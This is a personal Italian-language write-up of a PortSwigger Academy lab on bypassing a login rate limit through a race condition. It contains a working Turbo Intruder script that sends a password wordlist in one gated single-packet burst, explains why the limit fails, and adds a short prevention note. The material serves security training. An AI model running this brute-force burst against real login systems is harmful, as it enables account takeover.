# Lab 02 — Bypass del rate limit tramite race condition

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Race Conditions](../assets/badges/Category-race-conditions.svg)
![Difficulty: Practitioner](../assets/badges/Difficulty-Practitioner.svg)

**Italiano** · [English](../en/race-conditions/02-bypassing-rate-limits-via-race-conditions.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Practitioner |
| **Tempo effettivo** | circa 5 minuti sul timer del lab (più un ripasso di Python a parte, non cronometrato) |
| **Note sessione** | brute-force sulle password con gate + single-packet attack |
| **Strumento** | Burp Suite — Turbo Intruder |
| **Classe** | Race Condition / Rate Limit Bypass (CWE-307 / CWE-362) |

## Sintesi

lab risolto con ancora 10 minuti rimanenti dei 15 su timer, ho dovuto un attimo ripassare come si scrivesse python dato che l'ho sempre solo letto quindi dopo 10 minuti a ripassare ho fatto uno script (che delegherò qui sotto probabilmente) ed ha funzionato al primo tentativo (in realtà secondo perchè nel primo avevo selezionato uno script diverso sbaglio) e nulla il lab è stato estremamente divertente nonostante fosse facile perchè ho dovuto "reimparare" a sfruttare python oltre che a leggerlo, unica difficoltà che ho avuto è che non riuscivo a capire l'indentazione dato che quando lo leggo il cervello la ignora in automatico.

## Meccanismo e Attacco

Script Turbo Intruder (Python), con i miei commenti originali:

```python
def queueRequests(target, wordlists):
    with open(r"C:\Users\Lorenzo\Documents\appunti-bugbounty\cartella di txt di testo per i lab\123123.txt") as f:
        # qua scopro che mi conviene scrivere r prima delle "" per dirgli di prendere tutto alla lettera
        parole = f.read().splitlines()

    engine = RequestEngine(endpoint=target.endpoint,
                            concurrentConnections=100,
                            engine=Engine.BURP2
                            )

    for password in parole:
        engine.queue(target.req.replace('peter', password), gate='race1')

    # provo a scrivere in py per la prima volta (apparte una roba su colab)
    # la logica del lab è estremamente semplice il problema è che non ho mai scritto continuo a pensare

    engine.openGate('race1')


def handleResponse(req, interesting):
    # if req.response.status == 302:
    table.add(req)
# dopo i 9 minuti più impegnativi della mia vita sono riuscito a capire che devo mettermi in testa
# la indentazione se no non funziona come dovrebbe
# ok ora ho capito meglio l'indentazione avvio il test
# prima testo senza if
```

Tutte le richieste con le password della wordlist vanno nello stesso `gate` e vengono sparate insieme con `engine.openGate('race1')`: Turbo Intruder le manda nella stessa finestra TCP (single-packet attack), così il rate limit sul login — che conta i tentativi in una finestra di tempo — le vede arrivare come un unico blocco invece che come decine di richieste fallite in sequenza, e non scatta mai.

Risultato: in tabella una risposta ha status diverso dalle altre (302 invece di 200), è la password giusta per l'utente `peter`.

## Prevenzione e Note VDP

- Il blocco per troppi tentativi va applicato per account, in modo atomico (lock o contatore con vincolo a livello di database), non contando le richieste HTTP una per una man mano che arrivano.
